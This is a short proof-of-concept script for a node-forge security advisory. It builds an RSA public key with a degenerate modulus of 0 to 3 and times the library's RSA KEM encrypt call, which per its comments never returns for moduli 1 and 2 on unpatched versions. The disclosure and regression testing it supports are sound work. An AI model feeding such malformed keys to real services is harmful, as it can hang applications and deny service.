// Security Advisory PoC
//
// https://github.com/digitalbazaar/forge/security/advisories/GHSA-pfg3-2pqj-6j84
//
// Bhabani Sankar Das (@007bsd)
//
// Regression tests: tests/unit/kem.js.
//
// Run: node tests/pocs/ghsa-pfg3-2pqj-6j84.js <modulus: 0, 1, 2 or 3>
// (does not return for 1 and 2 without the fix)

const forge = require('../..');
const pki = forge.pki, B = forge.jsbn.BigInteger;
const n = new B(process.argv[2], 10), e = new B('3', 10);
// round-trip through PEM, as an application that imports a third-party key would
const key = pki.publicKeyFromPem(pki.publicKeyToPem(pki.setRsaPublicKey(n, e)));
const kem = forge.kem.rsa.create(new forge.kem.kdf1(forge.md.sha256.create()));
const t0 = Date.now();
try { kem.encrypt(key, 16); console.log('returned', Date.now() - t0, 'ms'); }
catch(err) { console.log('threw after', Date.now() - t0, 'ms:', err.message); }
